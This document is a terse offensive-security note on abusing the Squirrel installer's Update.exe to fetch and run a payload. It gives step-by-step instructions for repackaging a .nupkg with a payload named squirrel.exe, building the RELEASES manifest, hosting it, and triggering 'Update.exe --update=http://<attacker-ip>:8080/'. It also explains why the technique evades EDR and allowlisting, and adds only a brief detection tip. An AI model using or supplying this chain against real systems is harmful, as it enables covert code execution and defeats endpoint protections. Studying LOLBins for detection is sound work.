# Squirrel/NuGet Update Binary LOLBin Code Execution

Apps built w/ Squirrel installer ship `Update.exe`/`squirrel.exe` accepting `--update=<URL>` → downloads + executes NuGet package from attacker-controlled HTTP server. Legitimate, often code-signed binary → evades endpoint detection. No elevated privileges needed; payload executes as invoking user.

## Indicators

- `Update.exe` or `squirrel.exe` under `%LOCALAPPDATA%\<AppName>\` — Squirrel-managed app
- `RELEASES` manifest alongside update binary — definitive confirmation
- Electron-based or .NET desktop app (high Squirrel adoption)
- `Update.exe` code-signed by trusted vendor → viable allowlist bypass

---

## Exploitation

### Step 1: Craft Malicious NuGet Package

`.nupkg` = ZIP archive; payload must be at `lib\net45\squirrel.exe` — Squirrel auto-executes this path after extraction.

1. Extract existing `.nupkg`
2. Navigate to `Exploit-1.5.60-full\lib\net45\`
3. Replace contents w/ payload renamed `squirrel.exe`
4. Recompress as `.nupkg`

### Step 2: Generate RELEASES Manifest

```bash
sha1sum Exploit-1.5.60-full.nupkg && wc -c < Exploit-1.5.60-full.nupkg
# Output: fa8b87f0b995498a6e890c832dcaf968997608d4  Exploit-1.5.60-full.nupkg  4695
```

`RELEASES` file (hash uppercased, space-delimited):
```
FA8B87F0B995498A6E890C832DCAF968997608D4  Exploit-1.5.60-full.nupkg  4695
```

### Step 3: Host on HTTP Server

```bash
python3 -m http.server 8080
```

Directory:
```
./
├── Exploit-1.5.60-full.nupkg
└── RELEASES
```

### Step 4: Trigger Execution

```cmd
Update.exe --update=http://<attacker-ip>:8080/
```

Chain: fetch `RELEASES` → download `.nupkg` → extract → execute `lib\net45\squirrel.exe` — all through single `Update.exe` invocation.

---

## Discovery

```powershell
Get-ChildItem "$env:LOCALAPPDATA" -Filter "Update.exe" -Recurse -ErrorAction SilentlyContinue
Get-ChildItem "$env:LOCALAPPDATA" -Filter "squirrel.exe" -Recurse -ErrorAction SilentlyContinue
Get-ChildItem "$env:LOCALAPPDATA" -Filter "RELEASES" -Recurse -ErrorAction SilentlyContinue

%LOCALAPPDATA%\<AppName>\Update.exe --help  # Confirm --update flag accepted
Test-Path "$env:LOCALAPPDATA\<AppName>\RELEASES"
```

---

## Why This Works for EDR Evasion

- Signed binary from trusted vendor
- HTTP traffic to attacker server resembles routine update check
- Indirect exec: `Update.exe` → extracts `.nupkg` → spawns embedded binary
- EDR/app control commonly allowlists Squirrel update binaries

---

## Key Takeaways

- `Update.exe --update=<URL>` fetches + extracts + executes NuGet package from any attacker HTTP server — no privilege, no package signature check
- Payload must be at `lib\net45\squirrel.exe` within `.nupkg` ZIP — Squirrel auto-executes that path
- `RELEASES` file in `%LOCALAPPDATA%\<AppName>\` = definitive Squirrel identification
- Detect: `Update.exe --update=` args pointing to non-vendor URLs; `Update.exe`/`squirrel.exe` spawning children from `%TEMP%` or extraction dirs
- Related: Electron LOLBins (`electron.exe --browser-process-path=` for arb JS), NuGet as payload packaging/delivery, LOLBAS catalog
